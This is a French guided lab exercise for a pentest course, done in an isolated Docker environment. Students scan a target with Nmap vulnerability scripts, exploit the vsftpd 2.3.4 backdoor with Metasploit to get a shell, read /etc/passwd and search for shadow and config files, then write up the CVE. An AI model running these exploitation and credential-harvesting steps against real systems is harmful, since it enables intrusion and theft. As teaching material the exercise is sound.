# Exercice guidé — Analyse de vulnérabilités avec Nmap et Metasploit

## Objectifs

- Réaliser un scan de vulnérabilités complet avec Nmap NSE
- Utiliser Metasploit pour identifier et exploiter une vulnérabilité (environnement isolé)
- Comprendre le flux complet d'un pentest : scan → exploit → impact

## Avertissement

Ces manipulations se font **exclusivement** sur l'environnement Docker fourni. Toute utilisation sur d'autres systèmes est illégale.

## Matériel requis

```bash
cd environnement/
docker compose up -d
docker exec -it kali-vuln bash
```

---

## Partie 1 — Scan de vulnérabilités (25 min)

### Étape 1 : Scan complet avec Nmap

```bash
# Scan agressif avec scripts de vulnérabilités
nmap -sV -sC --script vuln 172.20.0.3 -oN scan_vuln.txt
cat scan_vuln.txt
```

**Question 1 :** Quelles CVE sont détectées ? Note les scores CVSS associés.

### Étape 2 : Scan spécifique SMB

```bash
nmap --script smb-vuln-ms17-010,smb-vuln-ms08-067,smb-enum-shares 172.20.0.3
```

**Question 2 :** Le service SMB est-il vulnérable à EternalBlue (MS17-010) ?

### Étape 3 : Rechercher les exploits disponibles

```bash
# Chercher des exploits pour vsftpd 2.3.4 (présent sur Metasploitable)
searchsploit vsftpd 2.3.4

# Chercher pour Samba 3.x
searchsploit samba 3
```

**Question 3 :** Quel exploit existe pour vsftpd 2.3.4 ? Quel est son impact (type d'accès obtenu) ?

---

## Partie 2 — Exploitation avec Metasploit (30 min)

### Étape 1 : Lancer Metasploit

```bash
msfconsole
```

### Étape 2 : Exploiter la backdoor vsftpd 2.3.4

```
# Dans msfconsole
search vsftpd
use exploit/unix/ftp/vsftpd_234_backdoor
show options
set RHOSTS 172.20.0.3
run
```

**Question 4 :** Quel type d'accès obtiens-tu ? Quel utilisateur es-tu sur la machine compromise ?

### Étape 3 : Investigation post-exploitation (dans le shell obtenu)

```bash
# Identifier l'utilisateur
whoami
id

# Lister les utilisateurs du système
cat /etc/passwd

# Rechercher des fichiers sensibles
find / -name "*.conf" -readable 2>/dev/null | head -10
find / -name "shadow" 2>/dev/null
```

**Question 5 :** Quelles informations sensibles trouve-tu ? Que peut faire un attaquant avec ces accès ?

### Étape 4 : Documenter la vulnérabilité

Recherche le CVE de vsftpd 2.3.4 :

```bash
# Quitter le shell (exit) et revenir dans msfconsole
exit

# Rechercher les infos CVE
search vsftpd
info exploit/unix/ftp/vsftpd_234_backdoor
```

**Question 6 :** Quel est le CVE ? Quel score CVSS ? Quelle version corrige cette vulnérabilité ?

---

## Partie 3 — Rédiger une fiche de vulnérabilité (15 min)

Rédige la fiche de vulnérabilité professionnelle pour vsftpd 2.3.4 :

```
Titre       :
CVE         :
Score CVSS  :
Description :
Preuve      : (résultat de la commande `id` après exploitation)
Impact CIA  :
Correction  :
```

---

La correction est disponible auprès de ton enseignant.
